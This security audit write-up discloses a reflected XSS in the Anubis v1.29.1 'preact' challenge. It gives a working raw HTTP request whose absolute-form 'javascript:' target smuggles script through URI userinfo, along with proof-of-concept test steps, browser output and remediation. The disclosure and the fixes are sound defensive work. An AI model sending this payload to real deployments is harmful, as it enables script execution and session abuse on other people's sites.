# Anubis v1.29.1: Additional Findings 18 (`preact` challenge executes attacker JavaScript via an absolute-form `javascript:` request target)

Companion to:

* [anubis-additional-findings-5.md](anubis-additional-findings-5.md) (absolute-form request targets poison `metarefresh`/`preact` challenge redirects)
* [anubis-additional-findings-9.md](anubis-additional-findings-9.md), [anubis-additional-findings-14.md](anubis-additional-findings-14.md) (challenge URL encoding / validator logging)
* [anubis-challenge-policy-binding.md](anubis-challenge-policy-binding.md) (challenge rule and metadata handling)

Target: `TecharoHQ/anubis` `v1.29.1` (`1b50fc19`). Verified against the
isolated copy at `/tmp/opencode/anubis-audit` with Go 1.27.5, the real
`preact` client bundle built from `lib/challenge/preact/js/app.tsx` and
`xeact.js`, and Chrome headless. The target checkout at
`/media/miku6/kubuntu_2404/home/miku/DOWN/pyani/anubis` was left untouched.

| # | Finding | Severity | Preconditions |
|---|---|---|---|
| 1 | When a policy rule selects the `preact` challenge, an HTTP/1.1 absolute-form request target with scheme `javascript` and a percent-encoded payload in the URI userinfo makes `preact.Issue` embed a `javascript:` URL as `preact_info.redir`. The preact page assigns that URL to `window.location.href`; Chrome percent-decodes the userinfo newline and executes the attacker's script in the challenge-page origin. | Medium–High (arbitrary JavaScript execution / reflected XSS in the Anubis/site origin; cross-user impact requires a victim request path that can carry an attacker-chosen `javascript:` absolute-form target) | A policy rule selects the documented `preact` challenge algorithm (for example `algorithm: preact` in a bot rule or threshold; not the shipped default policy, which uses `metarefresh`/`fast`/`argon2id`); the request reaching Anubis's Go HTTP server has an absolute-form request target with a non-HTTP scheme and attacker-controlled userinfo. A normal browser navigation sends origin-form, and browsers do not send `javascript:` request targets over HTTP; this is reachable from a custom/raw HTTP client, a proxy/forwarding path that preserves attacker-chosen absolute-form targets, or any deployment where the requesting client is attacker-controlled. |

## Summary

`preact.Issue` constructs the challenge submission URL by resolving against
the incoming request URL:

```go
// lib/challenge/preact/preact.go:52-64
u, err := r.URL.Parse(anubis.BasePrefix + "/.within.website/x/cmd/anubis/api/pass-challenge")
if err != nil {
	return nil, fmt.Errorf("can't render page: %w", err)
}

q := u.Query()
q.Set("redir", r.URL.String())
q.Set("id", in.Challenge.ID)
u.RawQuery = q.Encode()

loc := localization.GetLocalizer(r)

result := page(u.String(), in.Challenge.RandomData, in.Rule.Challenge.Difficulty, loc)
```

Go's `net/http` server accepts HTTP/1.1 absolute-form request targets. If the
request line is:

```http
GET javascript://%0Adocument.body.innerHTML='PWNED'%2F%2F@x/protected HTTP/1.1
Host: allowed.example
User-Agent: test
X-Real-IP: 127.0.0.1
Connection: close
```

then `http.ReadRequest` yields:

* `r.URL.Scheme = "javascript"`
* `r.URL.Host = "x"`
* `r.URL.Path = "/protected"`
* `r.URL.User` containing the percent-decoded newline, quote, and slash
  bytes from the userinfo

`r.URL.Parse("/.within.website/.../pass-challenge")` preserves the base URL's
scheme, userinfo, and host because the reference is an absolute path. The
resulting `u.String()` is:

```text
javascript://%0Adocument.body.innerHTML=%27PWNED%27%2F%2F@x/.within.website/x/cmd/anubis/api/pass-challenge?id=<uuid>&redir=javascript%3A%2F%2F%250Adocument.body.innerHTML%3D%2527PWNED%2527%252F%252F%40x%2Fprotected
```

The `preact` template stores that string in `preact_info.redir`. The real
bundled preact app computes the proof, applies its difficulty delay, and then
runs (`lib/challenge/preact/js/app.tsx:66-68`):

```ts
window.location.href = u(state.redir, {
  result: challenge,
});
```

where `u` (`lib/challenge/preact/js/xeact.js:73-80`) is:

```js
const u = (url = "", params = {}) => {
  let result = new URL(url, window.location.href);
  Object.entries(params).forEach((kv) => {
    let [k, v] = kv;
    result.searchParams.set(k, v);
  });
  return result.toString();
};
```

`new URL()` preserves the `%0A`, `%27`, and `%2F%2F` escapes in the
`javascript:` URL and appends `&result=<challenge answer>`. Navigating to that
string makes Chrome URL-decode the userinfo and evaluate the text after
`javascript:`. After the leading `//x/...` line comment, the encoded newline
ends the comment and the decoded code runs:

```js
document.body.innerHTML='PWNED'//@x/.within.website/...&result=...
```

The `%2F%2F` payload terminator becomes `//`, which comments out the trailing
authority, path, query, and appended `result` parameter. The script executes
in the challenge page's origin (the origin serving the Anubis challenge, i.e.
the protected site's origin).

Note that `r.URL.String()` inside the `redir` query parameter is
double-encoded (`%0A` becomes `%250A`), but that copy is not the part that
breaks out: the live `javascript:` base URL's `User` component is serialized
by `u.String()` as a single layer of percent escapes and survives in the URL
fetched by `new URL()`.

## Verified proof of concept

Temporary audit files added under `/tmp/opencode/anubis-audit/lib/`:

* `audit_preact_xss_test.go` — starts a real `lib.Server` with
  `test/gubal/preact.yaml` (`algorithm: preact`, `difficulty: 1`), opens a raw
  TCP connection, sends the `GET javascript://... HTTP/1.1` request above, and
  saves the exact server response to `/tmp/opencode/preact_response.html`.
* `audit_rawserver_test.go` — raw `net.Listener` helper for the test above.

Because the git checkout does not contain the generated client bundle, the
real bundle was built in the isolated copy before running the test:

```sh
cd /tmp/opencode/anubis-audit
PATH="$PWD/node_modules/.bin:$PATH" ./lib/challenge/preact/build.sh
go test ./lib -run TestAuditPreactAbsoluteJavaScriptXSS -v -count=1
```

The test observed `HTTP/1.1 200 OK` and the challenge page contained:

```json
{"challenge":"24115bc8...","difficulty":1,
 "redir":"javascript://%0Adocument.body.innerHTML=%27PWNED%27%2F%2F@x/.within.website/x/cmd/anubis/api/pass-challenge?id=01a2b938-f51e-7e97-8459-0349b9678518\u0026redir=javascript%3A%2F%2F%250Adocument.body.innerHTML%3D%2527PWNED%2527%252F%252F%40x%2Fprotected"}
```

(JSON parsing turns `\u0026` back into `&`.) The saved server response
contained the actual bundled `preact` JavaScript. Loading that exact page in
Chrome headless and allowing the difficulty-1 delay (`125 ms`) to elapse
produced:

```html
<html><head></head><body>PWNED</body></html>
```

The challenge page's original DOM was replaced by the attacker-chosen HTML,
confirming that the injected JavaScript ran in the page's origin rather than
being treated as an invalid URL.

## Why this is distinct from Additional Findings 5

Additional Findings 5 documents that an absolute-form `http://evil.example/...`
target poisons the challenge redirect to an attacker-chosen **HTTP origin**,
turning `metarefresh`/`preact` into an open redirect and leaking the preact
answer to that origin. It does not document:

* a `javascript:` scheme target;
* userinfo-controlled percent-encoded newline/JS injection;
* browser execution of the generated challenge URL as JavaScript;
* arbitrary script execution in the Anubis/site origin (XSS) rather than an
  origin transition.

This finding is the script-execution consequence of the same URL-construction
sink. A fix that only validates the `http`/`https` origin of redirects (or
only blocks unknown hosts) would still leave non-HTTP schemes and `r.URL.User`
effective and remain vulnerable to this payload.

## Scope notes

* `metarefresh` also inherits the attacker scheme/userinfo through the same
  `r.URL.Parse` call (`lib/challenge/metarefresh/metarefresh.go:31-50`), but
  Chrome ignores `javascript:` targets in `<meta http-equiv="refresh">`
  (tested with both path and userinfo payload variants). The `preact`
  challenge performs an explicit `window.location.href` assignment and is
  affected in Chrome.
* Normal browsers do not send an HTTP request with a `javascript:` request
  target. The practical cross-user precondition is therefore a victim's
  request traversing an attacker-influenced client/proxy that preserves an
  arbitrary absolute-form target, or any scenario where an attacker controls
  the client that loads the challenge page while the origin is sensitive
  (for example, an embedded/admin browser or shared session context). The
  server-side flaw itself is unauthenticated: the challenge request above
  needs no cookie and no solved challenge.
* The shipped default policy uses `metarefresh` for mild suspicion and
  `fast`/`argon2id` for higher thresholds, so default-policy deployments are
  not affected by this JavaScript-execution path unless the policy selects
  `preact`. `preact` is nevertheless a documented, registered challenge
  algorithm (`challenge.Register("preact", ...)` at
  `lib/challenge/preact/preact.go:39-41`;
  `docs/docs/admin/configuration/challenges/preact.mdx`; and
  `test/gubal/preact.yaml`).

## Impact

* **Arbitrary JavaScript execution in the Anubis/site origin** for a client
  that receives the crafted `preact` challenge page. The script can issue
  same-origin requests (including to protected application paths and APIs),
  read same-origin responses, and act with the victim's browser credentials
  for the site, in addition to defacing or replacing the challenge page.
* **No challenge solve required:** the exploit occurs while rendering the
  challenge, before the proof is validated.
* **Policy bypass / session abuse potential:** because the script runs at the
  site origin, it can read application data or invoke authenticated endpoints
  reachable by the victim's browser even though the challenge itself was never
  passed.

## Remediation

1. Build the challenge-submission URL from a server-side relative URL only,
   never by resolving against `r.URL`:

   ```go
   u := url.URL{
       Path: anubis.BasePrefix + "/.within.website/x/cmd/anubis/api/pass-challenge",
   }
   q := url.Values{}
   q.Set("redir", r.URL.RequestURI()) // or the validated relative path/query
   // ...
   u.RawQuery = q.Encode()
   ```

   This avoids inheriting `Scheme`, `Host`, and especially `User`.

2. At the HTTP boundary, reject absolute-form request targets that are not
   `http`/`https`, or reject all absolute-form targets if proxy-form requests
   are not intentionally supported. If absolute-form support is desired,
   clear `r.URL.Scheme`, `r.URL.Host`, and `r.URL.User` before policy and
   challenge rendering, and keep the actual authority in `r.Host` only.

3. Defense in depth: validate the generated challenge URL before embedding it
   in `metarefresh` or `preact_info`—require either a relative URL or an
   `http`/`https` URL on the configured public origin. Never pass userinfo
   through.

4. Add a regression test using a raw TCP connection with:

   ```http
   GET javascript://%0Adocument.body.innerHTML='PWNED'%2F%2F@x/protected HTTP/1.1
   Host: allowed.example
   ```

   Assert that the response's `preact_info.redir` starts with the relative
   `/.within.website/.../pass-challenge` path (or at least has no
   `javascript:` scheme and no userinfo). A browser test or direct assertion
   that the challenge URL contains no `%0A` in userinfo would also catch this.
